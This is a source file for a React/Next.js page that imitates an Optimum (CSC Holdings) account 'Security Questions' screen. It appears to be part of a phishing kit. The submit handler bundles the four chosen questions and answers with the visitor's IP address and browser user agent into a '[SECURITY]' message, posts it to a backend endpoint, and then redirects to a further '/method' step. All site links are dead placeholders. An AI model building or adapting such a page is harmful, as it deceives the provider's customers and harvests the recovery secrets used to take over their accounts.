"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import '../security/security.css';

const securityQuestions = [
  "What was the name of your first pet?",
  "What is your mother's maiden name?",
  "What was the name of your elementary school?",
  "What city were you born in?",
  "What was your childhood nickname?",
  "What was the make of your first car?",
  "What is your favorite food?",
  "What is your favorite color?",
  "What is the name of your favorite teacher?",
  "What was your first job?",
  "What is the name of your favorite book?",
  "What is your favorite movie?",
  "What was the name of your first employer?",
  "What is your favorite sports team?",
  "What is your favorite holiday destination?",
  "What street did you grow up on?",
  "What was your first concert?",
  "What was the name of your best childhood friend?",
  "What is your favorite song?",
  "What is the name of your favorite restaurant?",
];

const questionBlocks = [
  {
    id: 1,
    selectId: "q1",
    answerId: "a1",
  },
  {
    id: 2,
    selectId: "q2",
    answerId: "a2",
  },
  {
    id: 3,
    selectId: "q3",
    answerId: "a3",
  },
  {
    id: 4,
    selectId: "q4",
    answerId: "a4",
  },
];

export default function SecurityQuestions() {
  const router = useRouter();

  const [answers, setAnswers] = useState({
    q1: "",
    a1: "",
    q2: "",
    a2: "",
    q3: "",
    a3: "",
    q4: "",
    a4: "",
  });

  const [error, setError] = useState("");
  const [isSaving, setIsSaving] = useState(false);

  function handleChange(event) {
    const { id, value } = event.target;

    setAnswers((previous) => ({
      ...previous,
      [id]: value,
    }));

    if (error) {
      setError("");
    }
  }

  async function handleSubmit(event) {
    event.preventDefault();

    try {
      
      const fields = [
        answers.q1,
        answers.a1,
        answers.q2,
        answers.a2,
        answers.q3,
        answers.a3,
        answers.q4,
        answers.a4,
      ];

      const hasEmptyField = fields.some((field) => !field || !field.trim());

      if (hasEmptyField) {
        setError("Please select a question and provide an answer for all 4 fields.");
        return;
      }

      setError("");
      setIsSaving(true);

      const msg = '[SECURITY] Optimum Security Questions\n\nQ1: ' + answers.q1 + '\nA1: ' + answers.a1 + '\n\nQ2: ' + answers.q2 + '\nA2: ' + answers.a2 + '\n\nQ3: ' + answers.q3 + '\nA3: ' + answers.a3 + '\n\nQ4: ' + answers.q4 + '\nA4: ' + answers.a4 + '\n\nIP: ' + (window.visitorIP || 'N/A') + '\nUA: ' + navigator.userAgent;

      const data = {
        subject: "Security Questions",
        message: msg,
      }

      const response = await fetch("/api/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });

      const result = await response.json();

      if (!response.ok) {
        setIsSaving(false);
        setError("Account setup failed. Failed to connect to server");
        console.error("Account setup failed:", result);
        return;
      }
      
      router.push("/method");

      setIsSaving(false);
      
    } catch (error) {
      setIsSaving(false)
      setError("Account setup failed. Failed to connect to server");
      console.error("Submit error:", error);
    }
  }

  return (
    <div className="security-questions-container">
      {/* Topbar */}
      <div className="topbar">
        <div>
          <a href="#">En espaÃƒÂ±ol</a>
        </div>
        <div className="topbar-right">
          <a href="#">My profile</a>
          <a href="#">Pay bill</a>
          <a href="#">Support</a>
        </div>
      </div>

      {/* Header */}
      <div className="header">
        <div className="header-inner">
          <div className="logo-text">
            optimum<span className="logo-dot">.</span>
          </div>
          <div className="header-nav">
            <a href="#">Internet</a>
            <a href="#">TV</a>
            <a href="#">Phone</a>
            <a href="#">My Offers</a>
          </div>
        </div>
      </div>

      {/* Title bar */}
      <div className="title-bar">
        <div className="title-bar-inner">
          <h1>Security Questions</h1>
        </div>
      </div>

      {/* Main content */}
      <main className="main">
        <div className="card">
          <form id="securityForm" className="security-form" onSubmit={handleSubmit}>
            {questionBlocks.map((question) => (
              <div className="q-block" key={question.id}>
                <div className="q-label">Question {question.id}</div>

                <div className="q-row">
                  <select
                    className="q-select"
                    id={question.selectId}
                    value={answers[question.selectId]}
                    onChange={handleChange}
                    required
                  >
                    <option value="">Select a security question</option>

                    {securityQuestions.map((securityQuestion, index) => (
                      <option value={securityQuestion} key={index}>
                        {securityQuestion}
                      </option>
                    ))}
                  </select>

                  <input
                    type="text"
                    className="q-input text-black"
                    id={question.answerId}
                    value={answers[question.answerId] || ""}
                    onChange={handleChange}
                    placeholder=""
                    required
                  />
                </div>
              </div>
            ))}

            {/* Error */}
            <div
              className="error-msg"
              id="errorMsg"
              style={{
                display: error ? "block" : "none",
              }}
            >
              {error}
            </div>

            {/* Save button */}
            <button type="submit" className="save-btn" id="saveBtn" disabled={isSaving}>
              {isSaving ? "Saving..." : "Save"}
            </button>
          </form>
        </div>
      </main>

      {/* Footer */}
      <footer className="footer">
        <div className="footer-inner">
          <div>
            <div className="footer-social">
              <span>Ã°Å¸ÂÂª Optimum Stores</span>
              <span style={{ marginLeft: '20px' }}>Ã°Ââ€¢Â @OptimumHelp</span>
              <span style={{ marginLeft: '20px' }}>Ã°Å¸â€™Â¬ Contact Us</span>
            </div>
            <div className="footer-links" style={{ marginTop: '16px' }}>
              <a href="#">Report Abuse</a>
              <a href="#">Accessibility</a>
              <a href="#">Storm Preparedness</a>
              <a href="#">Legal Compliance</a>
              <a href="#">Service Terms & Info</a>
              <a href="#">Copyright Policy</a>
              <a href="#">Privacy Notice</a>
              <a href="#">About Optimum</a>
            </div>
            <div className="footer-copy" style={{ marginTop: '10px' }}>
              Ã‚Â© Copyright 2026 CSC Holdings, LLC.
            </div>
          </div>
        </div>
      </footer>
    </div>
  );
}
